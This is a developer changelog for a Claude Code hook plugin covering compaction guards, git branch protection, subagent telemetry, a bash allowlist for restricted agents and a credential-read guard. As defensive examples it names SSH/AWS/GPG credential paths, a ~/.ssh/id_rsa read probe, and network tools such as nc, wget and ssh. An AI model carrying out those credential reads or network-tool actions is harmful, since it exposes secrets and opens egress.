(count unchanged, 2026-08-12): the compaction layer stopped reading fields nobody writes, and stopped writing a field CC reads as something else (#3321 claims 2-4). FIRST, `isInImminentZone` compared the WRONG UNIT. Its input, `AccumState.estimatedTokens`, is written by exactly one hook, `posttool/context-crossing-warn`, registered under matcher `Read|Grep|Glob|WebFetch|WebSearch` — so it counts nothing from Bash, Edit, Write, agent results, MCP, or conversation turns — and it was compared against 85% of the WHOLE context window. A counter measuring a fraction of context checked against a full-context bar. Measured: 2,246 of 2,246 recorded PreCompact decisions since the gate landed returned `belowImminentZone`, 0 fired; the highest value any of 93 real state files ever held was 707,702 against an 850,000 bar. Lowering the bar would not have fixed it, because the denominator was wrong. New `lib/transcript-context.ts` reads CC's own reported usage instead: `transcript_path` is in the base payload of every hook event (the 2.1.228 shared builder returns `{session_id, transcript_path, cwd, prompt_id, permission_mode, agent_id, agent_type, effort}`), and the last main-chain assistant turn's `input_tokens + cache_creation_input_tokens + cache_read_input_tokens` IS the occupied context, same unit as the window, from the API rather than from `Math.ceil(text.length / 3.5)`. Sidechain entries are skipped because a subagent's context is not the session's, and the read is tail-anchored (256KB) because transcripts run to megabytes. No measurement returns null, never 0, and every caller treats null as "do not gate" — guessing low is precisely how the old gate became unfireable. `estimatedTokens` survives as estimator-accuracy telemetry and as the goal-trackers' recorded figure; nothing gates on it. SECOND, and shipped in the same change because the first one ARMS it: `pre-compact-task-done-prompt` took `_input` and never read `trigger`, so it would have vetoed AUTOMATIC compaction — the identical defect `pre-compact-guard` was fixed for three commits earlier, and worse here because a fixed gate turns a blocker with zero production history live. Auto now passes through as the first statement in the handler. Deliberately NOT demoted from `decision:'block'` to advisory, which the issue floated as an option: the 2.1.228 PreCompact aggregator reads `d.succeeded`, `d.blocked`, `d.output` and `d.command` and never reads a result's `systemMessage`, so an "advisory" on this event would be inert — exactly the class of dead output this issue is about. Block is the only channel PreCompact has, so the block stays and the trigger check bounds it. THIRD, `subagent-stop/unified-dispatcher` logged `is_fork` and `cache_hit_pct` from three payload fields CC does not send. #1227 took them off the 2.1.89 changelog without probing a payload. The 2.1.228 SubagentStop builder is `{...base, hook_event_name, stop_hook_active, agent_id, agent_transcript_path, agent_type, last_assistant_message, background_tasks, session_crons}` and SubagentStart is `{...base, hook_event_name, agent_id, agent_type}`; `is_fork` appears nowhere in any hook payload, its one occurrence in the binary being a field on CC's internal `tengu_agent_tool_selected` telemetry event. Measured across 11,020 real `subagent-quality.jsonl` rows: `cache_hit_pct` present in 0, `is_fork:true` in 0, `is_fork:false` in 11,020. Both columns removed rather than left reporting a constant, since a column that can only say one thing still reads as measurement. The three fields stay DECLARED in `types.ts` under a "NOT sent" note so the next reader finds the verdict instead of re-deriving it. `chain-patterns/references/fork-pattern.md` was corrected too: it documented a fork branch in the SubagentStart stager that has never existed in any hook. FOURTH, a defect found while probing the binary for the above and not named in the issue: on PreCompact, hook STDOUT is not an envelope channel. The aggregator collects `results.filter(d => d.succeeded && !d.blocked && d.output.trim())` into `newCustomInstructions`, which is passed as `customInstructions` into the compaction summary request — and for a command hook `output` is literally the process stdout when it exits 0 (`D = M ? (json.reason || stderr || "") : status===0 ? stdout : stderr`). So every ork PreCompact hook printing `{"continue":true,"suppressOutput":true}` was injecting that JSON into the prompt that writes the session summary, on every compaction; `suppressOutput` governs transcript display and does not touch this read. `emitHookResult` now suppresses stdout on PreCompact unless the result is a block, because CC reads a block from `json.reason` and excludes blocked hooks from the instruction join. The gate is by EVENT, not by hook name, because `lifecycle/webhook-forwarder` fires on both PreCompact and PostCompact and a name-based fix would have silenced the wrong one. New `__tests__/e2e/precompact-stdout-contract.test.ts` spawns the real `bin/run-hook.mjs` rather than importing a handler, because the defect lives in the emit path and no unit test on any hook's return value could ever have caught it. Why the first three survived: the tests pinned them. `pre-compact-task-done-prompt.test.ts` and `context-crossing-warn.test.ts` hand-built `AccumState` with `estimatedTokens` values the real writer could reach only for a session made entirely of file reads, then asserted the fire that only that impossible input produces — the same closed-loop fixture pattern as the `cacheReadTokens` tests deleted in #3427 and the TeammateIdle duration tests deleted in the payload-key fix. Both suites now drive the measured source; `transcript-context.test.ts` runs against real files on disk with the literal `usage` block observed in a live 2.1.228 transcript, deliberately not an fs mock, since a mock returning a hand-built shape would rebuild the same closed loop.

(count unchanged, 2026-08-12): `pretool/bash/git-validator` stopped judging a worktree session against the trunk, and the two mechanisms built to prevent that (#2363 worktree-awareness, #3411 shell_cwd) stopped being compensations for a branch read from the wrong directory. THREE defects, one root confusion: the hook carried two different notions of "where am I" and paired them. FIRST and load-bearing, `currentBranch` was `ctx.branch`, which `lib/context.ts:23` computes as `getCachedBranch(getProjectDir())`, and `getProjectDir()` reads the environment, which names the PRIMARY checkout. CC separately sends `project_dir` for where the session actually lives. For a session inside a linked worktree these disagree, so the guard paired the worktree DIRECTORY with the TRUNK's branch. Probed against the built alpha.24 bundle rather than argued: a payload with `project_dir` set to a worktree on `fix/3450-precompact-guard-auto` and no other signal was denied with "Cannot commit or push directly to 'main' branch" while nothing was on main, and the identical payload with `project_dir` set to the primary produced a byte-identical denial, which is how it was isolated. New `resolveSessionBranch()` reads the branch at the dir CC named, and fails closed: an absent, unreadable or `unknown` branch keeps `ctx.branch`, so a malformed payload can never launder a protected-branch push. SECOND, the shell_cwd path added by #3411 was dead in exactly the case it was built for. The WRITER (`posttool/bash/session-heartbeat-publisher:139`) keys state by `repoSlugFromCwd(getProjectDir())` while the READER keyed by `repoSlugFromCwd(input.project_dir || ctx.projectDir)`, and `repoSlugFromCwd` is only `basename()`. The two looked equivalent and are not: CC sends the worktree as `project_dir`, so the reader looked under `<state>/precompact-guard/<sid>.json` while the writer had written `<state>/orchestkit/<sid>.json`. BOTH files were sitting on disk for the same session, which is what exposed it. Path 3 therefore returned null for every worktree session. The reader now keys by the writer's directory; keying state and judging a branch are different questions and no longer share one variable. THIRD, the denial text asserted "This guard reads the COMMAND STRING, not the shell's working directory, so a `cd` you ran earlier is invisible to it." That was true before #3411 and false after, and it collapsed two situations an operator cannot otherwise distinguish: "the guard lost track of your cwd" versus "your cwd really is the trunk". It now branches on `effectiveDir === null` and, in the lost-track case, names the actual cause: shell_cwd is CLEARED rather than guessed by any `cd` that cannot be read statically (`cd "$VAR"`, bare `cd`, `pushd`/`popd`, per `lib/shell-cwd.ts:75,91`), which is fail-closed and correct but invisible. Worth knowing because the repo's own worktree helper prints `WT=$(...) && cd "$WT"`, i.e. following the documented workflow is what clears the record. Why this survived: `git-validator-worktree.test.ts` has been green throughout while writing its fixtures with a local `writeShellCwdState()` keyed by the TEST's project dir, so it validated the reader against state keyed the way the reader happened to read, never the way the writer writes. That file now mocks `getProjectDir` so writer and reader agree on one directory, as they must in production. Four new tests; TWO are true controls that fail against the code they replace (worktree `project_dir` judged against trunk, shell_cwd unfindable under a worktree slug) and two are fail-closed guards that pass vacuously against it, recorded as guards rather than counted as controls.

(count unchanged, 2026-08-12): `lifecycle/pre-compact-guard` stopped blocking AUTOMATIC compaction, and its liveness signal became a real one. The hook took `_input` and never read it, so it could not tell CC's automatic compaction from an explicit `/compact`, and `trigger` ('auto' | 'manual') has been typed and binary-verified in `types.ts` since 2.1.227, so the information was sitting in the payload the whole time. The consequence is worst exactly when the hook matters least: at the context ceiling CC prints "Context limit reached · /compact or /clear to continue" and then runs auto-compaction, the guard vetoed it, and the only remaining exit was `/clear`, which discards the session state the guard exists to protect. Observed live 2026-08-12 in session `0de8dd40` at 100% context. The remedy the block message offered was unreachable from there too: `CLAUDE_CODE_ALLOW_COMPACT_DURING_AGENTS` is read from the hook process env, which is inherited fixed at CC launch, so acting on the advice required a restart that loses the same context. Auto now passes through unconditionally as the FIRST statement in the handler, ahead of the env check, and the message no longer implies a mid-session escape: it names the repeat, states that auto-compaction is never blocked, and scopes the env var to future sessions. Manual `/compact` still blocks; that case is the hook's actual purpose and is unchanged. SECOND defect, independent of the first: "active" was recency, not liveness. `subagent-spawns.jsonl` is a spawn-INTENT log written by `subagent-validator` (`source: 'start'`) and `pretool/task/spawn-intent-logger` (`source: 'pretool'`), and NOTHING anywhere writes a completion record. Measured on the author's log: 839 lines, `{start: 694, pretool: 145}`, zero terminal entries, and the SubagentStop hooks write to entirely different files. So an agent that finished ten seconds after spawning still blocked compaction for the remaining ~5 minutes, and the guard had no way to know. Fixed by preferring `input.background_tasks`, CC's authoritative live-task list (2.1.145+), which `subagent-stop/watchdog` has already consumed since #1882 for the same class of phantom-agent bug. When that array is present it is trusted EXCLUSIVELY, including when it is EMPTY, because an empty list means nothing is running regardless of what the intent log recorded minutes ago, and treating empty as "no signal" would reinstate the defect. The timestamp window survives only as the fallback for CC below 2.1.145. Deliberately NOT fixed by writing our own completion records into `subagent-spawns.jsonl`: `watchdog` reads the last 20 lines of that file and treats every entry as a live spawn, so appending terminal rows there would have made the watchdog report completed agents as hung, trading one phantom-agent bug for another. THIRD, the fallback now dedupes by `agent_id`, keeping the newest row per agent. One agent is logged twice by design (once per writer) and observed logs also carry repeat `start` rows for a single `agent_id` across SendMessage resumes (`ackleg2-342893b6ee509b85` appears at both 05:46:47 and 05:50:49), so `active.length` counted one agent as several and the block message named it repeatedly. Entries without an `agent_id` cannot be correlated and are each kept as their own. FOURTH, defect 2 got an actual remedy rather than only honest wording: the first manual `/compact` blocks and drops a session-keyed marker at `.claude/state/precompact-confirm-<sessionId>.json`, and a second within 60s consumes it and proceeds. That is the only override reachable from inside a session the guard has already stopped, which is the whole complaint: an env var fixed at CC launch is not an escape hatch for someone already trapped. The marker follows the `nudge-outcome-state.ts` convention, and every write is best-effort because a failed write costs the user one extra `/compact` but must never change the verdict or throw out of the hook. Auto deliberately does NOT consume the marker, since it never blocks and so never needs a confirm; a test pins that, otherwise an auto pass could silently spend a confirm a manual attempt was holding. Why this survived: all five existing tests passed and still pass, because every one of them constructs an input with no `trigger` and no `background_tasks`, which exercises only the fallback path. Of the eight new tests, six are true controls that FAIL against the code they replace (the four liveness/auto ones: auto-compaction blocked, empty `background_tasks` ignored, live `background_tasks` unread, duplicates counted twice; plus two confirm ones: no marker written on first block, repeat not honoured). The remaining two confirm tests pass vacuously against the prior code because it blocked unconditionally and never unlinked, so they are recorded here as regression guards, not as controls: counting them as controls would be the exact green-test-beside-an-inert-control failure this changelog keeps documenting.

(count unchanged, 2026-08-12): `agent/restrict-bash` executed for the first time, and the `if` gate on the `PreToolUse`/`Bash` matcher block was removed (#3430, #3438). The hook had zero registrations in `hooks.json` and zero timing entries across 193,606 telemetry rows: the allowlist was well-built (40 entries, deny-by-default, correct compound handling) and had simply never run, so every unit test of it passed against a control nobody was subject to. It is now member 4 of `sync-bash-dispatcher`. Three findings came out of wiring it, each of which would have shipped a control that looks live and is not. FIRST, the mechanism named in the issue's own decision comment does not work: that dispatcher's only matcher block carried `"if": "Bash(git *) || Bash(npm *) || ..."` admitting 13 command prefixes, so routing a deny-by-default allowlist through it leaves 28 of the 32 allowlisted head-commands never evaluated (`ls cat grep jq rg find gh …`) while `ssh`, `wget`, `nc`, `scp` are silently allowed — and the issue's required gate ("assert a `restrict-bash` timing entry appears") would have PASSED anyway, because `git status` reaches the hook. An enumerated gate cannot front a deny-by-default allowlist at all: whatever is not enumerated is never judged. The gate is therefore deleted rather than widened, which is also the whole of #3438 (`network-egress-guard` had the identical problem and could only see 1 of the 7 vectors it documents). SECOND, identity moved from `process.env.CLAUDE_AGENT_ID` to the payload (`input.agent_type ?? input.subagent_type`, through `normalizeAgentName` because CC sends `ork:`-prefixed names — matching bare names is the #3354 defect). The env var has no guarantee of being set inside a globally-registered hook, and reading `'unknown'` there would make the control restrict every session or none. The new guard is an allowlist of RESTRICTED AGENTS rather than a test for "am I a subagent", so an absent or unrecognised identity falls through to `outputSilentSuccess()` — today's exact behaviour — making the change safe whether or not the payload carries the field. THIRD, member ORDER decides which verdict wins, because the dispatcher short-circuits on the first non-silent result: with `restrict-bash` placed after `network-egress-guard`, a restricted agent running `nc -l 1234` got `ask` (a prompt a human might approve) instead of the `deny` its allowlist demands. It now sits before egress-guard and after the universal blockers, so the strictest applicable control decides for the 7 agents it governs while every other session pays one Set lookup. Also removed from the allowlist: `python -c`, `python3 -c`, `node -e`, `node --eval`. Those are arbitrary code execution filed under "Misc read-only", and they contradict the hook's own denial text ("this agent investigates and reports — it does not modify the system"); they were harmless while the control was inert, but activating it would have shipped a live bypass. Cost of removing the gate, measured before committing rather than assumed: 47.9 ms per Bash call end to end, of which 33.6 ms is bare node startup, against the 50 ms `PreToolUse` budget — the process spawn dominates and headroom is thin, so `__tests__/agent/restrict-bash-budget.test.ts` asserts the in-process member chain stays cheap (it cannot assert wall-clock without being flaky on CI runners). Positive control in `__tests__/agent/restrict-bash-dispatcher.test.ts` covers all four required cases plus the two regressions found while writing them; case 3 (no `agent_type` is untouched) is the one that catches restrict-every-session, and case 4 deliberately asserts on commands OUTSIDE the old 13 prefixes, since asserting on `git status` would have passed under the broken design too.

(count unchanged, 2026-08-10): `posttool/bash/session-heartbeat-publisher` now tracks the persistent Bash shell's cwd, and `pretool/bash/git-validator`'s third resolution path became real for the first time (#3411). The validator resolves where a git command will run from `git -C <dir>`, then a `cd` in the same command, then `shell_cwd` from session state. That third path was credited to `lifecycle/cwd-changed` and had never once executed: CC does not fire `CwdChanged` for a `cd` inside a Bash tool call, so on the author's machine 1763 recorded session-state files contained ZERO `shell_cwd` keys and `hooks.log` held exactly one `cwd-changed` line, which was a synthetic probe written during this investigation. Everything about that hook is correct (registered in both `hooks.json` and `entries/lifecycle.ts`, payload keys `old_cwd`/`new_cwd` matching what the 2.1.226 binary documents and builds, and a well-formed synthetic payload produces a correct write on the first try); the event simply does not arrive. Consequence for the operator: hook processes are spawned with cwd = the PROJECT dir, so a bare `git commit`/`git push` issued while the shell sat in a feature-branch worktree was judged against the primary tree and denied as "Cannot commit or push directly to 'main'" while nothing was on main. Measured cost on 2026-08-10: eight denials logged to `permission-feedback.log` between 16:14 and 16:21, each recording branch `main`, all on correct work, and the operator had to discover by trial that `git -C <dir>` and `cd <dir> && git ...` were the two accepted spellings. Since the command string is the ONLY place this information exists, new `lib/shell-cwd.ts` derives the effect of a command on the shell's cwd and the heartbeat publisher persists it; that hook was chosen because it already owns the state write, so tracking adds no I/O, and it still adds none for a command that neither cds nor touches git. Failure modes lean deliberately: a `cd` inside `sh -c '...'` or `( ... )` reports UNCHANGED because the parent shell genuinely does not move, a `cd` to a non-existent path leaves the record alone because that `cd` failed, and `pushd`/`popd`/bare `cd`/`cd -` DROP the record so the validator returns to its fail-closed verdict rather than trusting a stale directory. Relative targets compound against the running value, so `cd a && cd b` lands in `<base>/a/b`. Two things the issue claimed that measurement refuted, recorded so nobody re-fixes them: `cd X && git add -A && git commit` was NOT broken (`locateGitSegment` carries `cdTarget` across segments, so it resolved correctly all along), and the `-C` match needs no un-anchoring because it runs against the already-sliced git segment. The remediation text's `gh pr create --base dev` was real, and is now just `gh pr create`: `dev` is HQ's convention and wrong in this repo, and since the hook ships to other repos, naming ANY base can only be wrong somewhere, while `gh` already defaults to the repo's own. Why this survived so long is the useful part: `git-validator-worktree.test.ts` has asserted "commit from a feature-branch worktree (shell_cwd) is not blocked" since #2363 and has been green throughout, because the test calls its own local `writeShellCwdState()` helper. It validated the reader against state no writer ever produced, which is half a contract reported as the whole one. The new `__tests__/integration/shell-cwd-contract.test.ts` never writes state itself, drives the real publisher for every case, and each assertion carries the negative control that fails without the fix. Verified additionally against a freshly built bundle rather than only vitest: bare commit DENY with no tracked cwd, `shell_cwd` on disk after a `cd`, bare commit and bare push both "not blocking", and the DENY returning after a `cd` back to the primary tree.

(count unchanged, 2026-08-10): `pretool/bash/gh-label-enforcer` and `pretool/bash/gh-milestone-enforcer` gained repo-scope awareness and the label enforcer stopped denying (#3389). Both hooks were pure flag parsers with no notion of which repo they were governing, so on 2026-08-10 a `gh issue create --repo herdrdev/herdr ...` (a third-party repo) was hard-denied for missing a label from THIS project's taxonomy, and the milestone enforcer nudged about our sprint tracking on the same foreign repo. Both now skip entirely when the command carries an explicit `--repo`/`-R` flag or `GH_REPO=` prefix (new shared `lib/gh-command.ts`); the hooks cannot verify a foreign repo's label vocabulary without network calls, and appending a label that does not exist there turns a nit into a hard `gh` failure, so out-of-scope is the honest posture. Second change: for a simple in-repo `gh issue create` without `--label`, the enforcer now REWRITES the command via `updatedInput` (CC 2.1.25), appending a label inferred from the `--title` (docs outranks bug so "fix typo" lands as docs; default `chore`), with an `additionalContext` note naming what was added — the old `outputDeny` cost the whole turn over a nit the hook could fix itself. No `permissionDecision` is set on the rewrite, so it still rides through the normal permission prompt. The #3283 compound-command carve-out is unchanged: appending to a compound string cannot target the right segment without a real parser, so compounds keep the advisory. The `sync-bash-dispatcher` merge loop was verified to propagate `updatedInput` + `additionalContext` from a single hook result before this was built, so the auto-correct is load-bearing, not a #3386-class silent no-op.

(219 -> 215, global 153 -> 149, 2026-08-09): retired ork's ownership of worktree provisioning. Removed the entire `WorktreeCreate` event key plus `worktree/worktree-provisioner`, `worktree/exit-finalizer` and `worktree/worktree-lifecycle-logger`, and deleted `lib/children-bus.ts` and `lib/monorepo-advisory.ts` whose only callers those were. The decisive fact came off the shipped 2.1.226 binary rather than the docs: `hasWorktreeCreateHook()` (`UHe`) returns true if ANY hook is registered on `WorktreeCreate` — plugin hooks included, with no filter on `async` and no check that the hook returns a path — and its single call site takes the hook branch or the native branch, never both. So registering a provisioner did not extend CC's provisioning, it REPLACED it, and every feature ork did not reimplement died silently: `.worktreeinclude`, `worktree.baseRef`, `settings.local.json` propagation into the worktree, `core.hooksPath` pointed back at the main repo, PR-based worktrees (`pull/N/head`), realpath containment verification, `git worktree lock`, and branch deletion on cleanup. ork reimplemented exactly two of the twelve things the native branch does (path placement and `worktree.sparsePaths`), while four ork reference docs continued instructing operators to set `worktree.baseRef`, which had been inert for them the whole time. Removal was also broken, not merely absent: CC dispatches `WorktreeRemove` only for hook-created worktrees and refuses when the directory is non-empty, which a real worktree always is, and the `git worktree remove` fallback lives in the `!hookBased` branch — so provisioned worktrees leaked. Measured on the author's machine 2026-08-09: `worktree-events.jsonl` held 11 lines all-time of which exactly ONE came from a real worktree (2026-07-18, `rows_updated: 0`), the other ten from vitest temp dirs writing into the live project log; three `worktree-pending` markers were uncleaned, one from 2026-08-06 and two from agents that had completed minutes earlier in the same session. The `worktree_links` cascade `exit-finalizer` existed to run has never fired in production: the only `INSERT INTO worktree_links` in the entire repo is in `__tests__/worktree/exit-finalizer.test.ts:53`, so the UPDATE always matched zero rows, which the one real log line confirms. The schema itself is left alone deliberately — editing a shipped migration does not affect databases that already ran it and would drift fresh installs from existing ones; the table's fate belongs to #3353, which now has no reader left to weigh. `WorktreeCreate`'s `lifecycle/webhook-forwarder` entry had to go with the rest even though it is pure async telemetry, because the gate does not care what a hook does: leaving it would keep CC out of its own provisioning path with nothing left to provision, which is strictly worse than either end state. The pre-#3315 wiring assertions in `hooks-json-wiring.test.ts` were INVERTED rather than deleted, so re-registering anything on that event fails the suite. The `.worktreeinclude` semantics ork would have had to maintain forever are non-trivial and were reverse-engineered during the investigation (gitignore-syntax patterns matched only against `git ls-files --others --ignored --exclude-standard`, i.e. ignored-and-untracked files only, with directory entries expanded by literal-prefix probe), which is itself an argument against carrying an approximation of someone else's reference implementation.

(218 -> 219, global 152 -> 153, 2026-08-09): added `pretool/read/credential-read-guard`, the first PreToolUse hook on the Read tool that can deny. `src/settings/ork.settings.json` has declared five `Read(...)` deny rules since v7 (`~/.aws/credentials`, `~/.ssh/**`, `~/.gnupg/**`, `~/.netrc`, `~/.npmrc`), and none of them has ever enforced anything: a PLUGIN settings.json is not a settings scope Claude Code reads, so those five lines are documentation that looks like a control. The hook estate did not cover the gap either. Before this change ork registered 19 `pretool/bash/*` hooks and 3 `pretool/write-edit/*`, but the only `pretool/read/*` hook was `tldr-summary`, which is an advisory summarizer that returns silent success on every path it does not summarize. Measured 2026-08-09: a probe of `{"tool_name":"Read","tool_input":{"file_path":"~/.ssh/id_rsa"}}` returned rc=0 with NO `permissionDecision` from every registered hook, so those paths were protected by nothing. This is protection that never existed, not protection that regressed, which is why it does not appear as a fixed count elsewhere. Matching is POST-RESOLUTION and deliberately two-formed, because a single form leaks in one direction: the lexically resolved path (`~` expanded via `os.homedir()`, `..` collapsed by `resolve()`) catches traversal like `/tmp/../Users/me/.ssh/id_rsa` AND catches a guarded path that is itself a symlink pointing out of the tree, while `resolveRealPath()` from `lib/path-containment.ts` catches a symlink outside the tree pointing IN (`/tmp/leak -> ~/.ssh/id_rsa`). A hit on either denies. Containment uses the existing `isInsideDir()` (a `relative()` test, not `startsWith()`), so `~/.sshevil/` does not match `~/.ssh` (test-probed). The rule table is anchored 1:1 to the five declared paths, each rule anchored to an absolute path under the real home, so a repo-local `.npmrc` is untouched (probed: allowed) and no ordinary repository file can match. Judgement call worth recording: a bare `~/.ssh` DIRECTORY read is DENIED, not allowed. Listing the directory is the recon step that precedes reading a key, the declared contract was already tree-scoped (`~/.ssh/**`), and no legitimate workflow needs the agent to enumerate it. The catch-all passes through rather than failing closed: the only inputs that reach it are ones we could not resolve to a path at all, which by construction cannot be a guarded credential path, and failing closed there would break every Read in the session on an unrelated bug. NOT added to `lib/security-hooks-registry.ts`; that set is a fixed six pinned by `security-critical-hooks.test.ts` and widening it is a separate decision. One probe artifact worth knowing before someone re-discovers it as a bug: a hand-written probe payload that omits `hook_event_name` makes `run-hook.mjs` fall back to `hook_event = 'unknown'`, and the #1794 output guard then strips `hookEventName` from the deny envelope and warns on stderr. With the real CC payload (`hook_event_name: "PreToolUse"`) the envelope is intact and the deny is well-formed. Registered in BOTH `hooks.json` (first in the Read matcher, ahead of tldr-summary) and `entries/pretool.ts`; the pair was verified load-bearing by removing ONLY the entries-map record, rebuilding, and confirming the same payload silently returns `{"continue":true,"suppressOutput":true}` with no decision, which is the #959 dead-hook signature exactly.

(count unchanged, 2026-08-02): `pretool/bash/git-validator` branch-protection gained branch-SWITCH awareness — the TOCTOU sibling of #2363's worktree awareness. The validator judged `ctx.branch` (the branch at PreToolUse time), but a compound command may switch branches before it mutates: `git checkout -b feat/x -q && git commit ... && git push` fired from main is exactly the workflow the hook's own error message prescribes, yet it was denied. Two live false positives on 2026-08-02 alone (the #3245 rebase retry and the #3241-era branch+commit chain); the same defect existed independently in the user-global `~/.claude/hooks/block-direct-dev-main-push.sh` and was fixed there the same day with matching semantics. New `extractPreCommitSwitchTarget()` returns the LAST `git checkout <b>` / `checkout -b <b>` / `switch [-c] <b>` target preceding the first `git commit`/`git push`; a non-protected target allows with context, a protected target (`git checkout main && git push`) still blocks, file restores (`checkout -- <paths>`, `checkout <ref> -- <paths>`) are not switches, and a switch AFTER the mutation does not rescue it. 9 new tests in `git-validator-worktree.test.ts` pin both incident commands verbatim plus the still-block matrix.

(count unchanged, 2026-08-01): prompt/multi-step-task-nudge added INSIDE prompt/unified-dispatcher (no hooks.json entry), plus task-usage telemetry in stop/task-completion-check. CLAUDE.md's "Use TaskCreate for 3+ step work" rule had NO enforcement and NO measurement: the one hook ever written for it (`pretool/task/task-existence-gate.ts`, 2026-03-11) was never registered in either hooks.json or the entries map — the #959 pair, both halves missing — and even wired it would not have helped, since it matches PreToolUse[Agent] inside active pipelines only and exempts Explore/general-purpose/Plan/claude-code-guide/statusline-setup plus all background spawns, i.e. every agent ordinary sessions use. Measured consequence (2026-08-01 session): ~7 harness task reminders, a different judgement call each time. The fix uses only surfaces verified live the same day: a UserPromptSubmit sub-hook detects 3+ step shape (2+ list items, 3+ distinct build-verbs, or 2 verbs + sequencing; explicit todo/task mentions bypass the throttle) and injects an advisory TaskCreate re-anchor, throttled at 1st-then-every-6th; the CC-native TaskCreated event (shipped 2.1.84; this session's own TaskCreates observed in `.claude/logs/task-creations.jsonl` within seconds) silences it PERMANENTLY for the session via a 16KB tail-read of that log (`lib/task-usage-signal.ts`, fails closed as "tasks exist" so a read error can never mean per-turn noise); and Stop-side, task-completion-check appends per-session `task-nudge-outcomes.jsonl` telemetry (qualifying_prompts × tasks_used) with a state-transition guard capping it at 2 lines/session, because Stop fires per turn (measured 1,236 Stops across ~350 sessions), giving the rule its first denominator — read by `scripts/task-compliance.mjs` (added same day: telemetry without a consumer is proto-theater, per the 2026-08-01 audit), which prints the compliance rate over a window and is registered in telemetry-inspect's inventory. Deliberately advisory end to end — TaskCreated supports blocking since 2.1.89 and this uses none of it; a blocking task gate trains `--no-verify` reflexes. The dead task-existence-gate is left untouched for a separate wire-vs-delete decision. 16 tests, fixtures verbatim from the motivating session, including a documented MISS case (terse asks stay quiet: precision over recall) and the counter-advances-while-silenced invariant the telemetry depends on.

(count unchanged, 2026-07-30): `subagent-stop/output-validator` stopped being a kill-switch on five sibling hooks. It read `input.agent_output || input.output || ''` and pushed a validation ERROR when that was falsy, and any error makes it return `continue: false`. Claude Code delivers NEITHER field at SubagentStop: 0 of 11,319 captured rows carried either, already recorded in `subagent-stop/unified-dispatcher.ts` (#3034). Since `sync-subagent-stop-dispatcher` short-circuits on the first `continue: false` (line 67) and output-validator sits at index 0 of a 6-entry `SYNC_HOOKS` array, the hook blocked on effectively 100% of real events and the five hooks queued behind it never executed: `auto-spawn-quality`, `multi-claude-verifier`, `subagent-quality-gate`, `retry-handler` and `skill-channel-tracker`. Note `retry-handler` is functional logic, not telemetry, so this was never only an observability bug. Measured consequence: `skill-channels.jsonl` held 559 rows across all 16 copies on the author's machine with ZERO tagged `channel:"subagent"`, against 107+ real `Skill` tool_use blocks present in sub-agent transcripts, for roughly two months. Fix distinguishes "CC never sent the field" from "the agent returned an empty string": `rawOutput = input.agent_output ?? input.output`, `outputDelivered = typeof rawOutput === 'string'`, and Checks 1 and 2 are gated on `outputDelivered`. An absent payload field is a contract fact, not an agent defect. Deliberately NOT fixed by reordering `SYNC_HOOKS` (that hides a broken validator) nor by blanket `continue: true` (that discards block semantics where they are legitimate) — an explicitly delivered empty string still blocks, and there is a test pinning that so the gate cannot be "fixed" by disabling it. Also corrected two tests in `output-validator.test.ts`: one asserted `continue === false` for an absent field, which was the bug written down as a contract; the other claimed to cover a null-ish field but passed `undefined` into a defaulted parameter, so JS default substitution turned it into a duplicate of the empty-string case and it verified nothing. New `sync-subagent-stop-dispatcher.test.ts` (7 tests) is the first integration test for that dispatcher at all, which is why this survived: every hook in the array had a green unit test, and `skill-channel-tracker.test.ts` calls its handler directly and never touches the dispatcher that starved it. The invariant it pins is structural — the dispatcher's only early return is the `continue === false` short-circuit, so asserting `continue !== false` on the real CC payload proves every hook was reached.

(count unchanged, 2026-07-28): `processTerminationAsk()` now requires COMMAND POSITION, and `-f` precision is judged by breadth rather than punctuation. Two defects, reported from the field as "this happens in multiple repos". First: the segment test was `command.match(/\b(kill|pkill)\b[^&|;]*/i)`, which matched the word ANYWHERE in the string, including inside a quoted argument. So commands that terminate nothing at all prompted: `grep -rn "pkill" src/`, `echo "use pkill -f ..." >> NOTES.md`, `git commit -m "stop pkill prompts"`, `sed -n '/pkill -f/p' file`. Every repo where process cleanup is discussed in code, docs or commit messages hit it, which is why it read as the hook being broken everywhere rather than as one rule being wrong. Replaced by `terminationCommandSegment()`, which walks the string tracking quote state (same approach this file already uses for interpreter pipes, because a `|` inside quotes is literal text) and only accepts the word at the start of a command: string start, or after `|`/`;`/`&`/`(`/newline, with `sudo`/`then`/`do`/`else`/`time` treated as passthrough. Second: the `-f` carve-out demanded a path separator or a script extension, so every ordinary binary name still asked. `pkill -f agent-browser` prompted on every invocation despite naming exactly one program. Inverted to match the rule's own stated criterion, which is breadth: ask when the `-f` target is a bare generic runtime (`node`, `python3`, `bash`, `npm`, ...) because that matches a CLASS and on a multi-session machine takes out every session; allow a specific binary name. 17 new tests pin both halves (6 inert-mention cases, 4 real-termination-after-operator cases so the position fix cannot silence genuine kills hiding behind a pipe or `&&`, 4 specific-binary allows, 3 generic-runtime asks); 173 tests total across dangerous-command-blocker + bypass-mode-ask-gate.

(219 -> 218, skill-scoped 22 -> 21, 2026-07-28): removed `skill/release-state-loader`. Its only consumer was the `release-checklist` skill (PreToolUse/Read, `once:true`), deleted in the same change as one of 9 unreachable orphan skills. Deleting the consumer left the hook registered in `entries/skill.ts` with nothing able to dispatch it, which is precisely the #959 dead-hook class: present in the registry, unreachable from `hooks.json` union agent/skill frontmatter. `scripts/validate-registry.mjs` caught it as a NEW DEAD HOOK on CI, and separately caught the count drift this description had not been re-stamped for. Worth noting for future skill deletions: removing a skill that owns a skill-scoped hook is a two-part change, and re-stamping only `manifests/ork.json` and `README.md` is not enough, because `hooks.json`'s own description carries the count too (`.claude/rules/count-sync.md` step 3). `releaseStateLoader` and its now-orphaned `readPackageJson` import were deleted from `skill/context-loaders-git.ts`; the other four loaders in that file are untouched and still wired.

